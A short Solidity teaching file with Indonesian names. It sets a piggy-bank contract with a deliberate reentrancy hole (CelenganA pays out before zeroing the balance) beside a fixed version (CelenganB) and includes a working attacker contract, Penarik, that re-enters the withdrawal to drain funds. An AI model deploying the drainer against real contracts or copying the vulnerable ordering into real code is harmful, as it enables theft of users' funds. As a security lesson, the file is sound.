// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

/// Kontrak contoh untuk visual. Versi A dan B hanya berbeda di letak satu baris.
interface ICelengan {
    function setor() external payable;
    function tarikSemua() external;
}

contract CelenganA is ICelengan {
    mapping(address => uint256) public saldo;

    function setor() external payable {
        saldo[msg.sender] += msg.value;
    }

    function tarikSemua() external {
        uint256 jumlah = saldo[msg.sender];
        require(jumlah > 0, "saldo nol");
        (bool ok, ) = msg.sender.call{value: jumlah}("");
        require(ok, "kirim gagal");
        saldo[msg.sender] = 0;
    }
}

contract CelenganB is ICelengan {
    mapping(address => uint256) public saldo;

    function setor() external payable {
        saldo[msg.sender] += msg.value;
    }

    function tarikSemua() external {
        uint256 jumlah = saldo[msg.sender];
        require(jumlah > 0, "saldo nol");
        saldo[msg.sender] = 0;
        (bool ok, ) = msg.sender.call{value: jumlah}("");
        require(ok, "kirim gagal");
    }
}

contract Penarik {
    ICelengan private kontrakCelengan;

    constructor(ICelengan celengan) {
        kontrakCelengan = celengan;
    }

    function mulai() external payable {
        kontrakCelengan.setor{value: msg.value}();
        kontrakCelengan.tarikSemua();
    }

    receive() external payable {
        if (address(kontrakCelengan).balance >= msg.value) {
            try kontrakCelengan.tarikSemua() {} catch {}
        }
    }
}
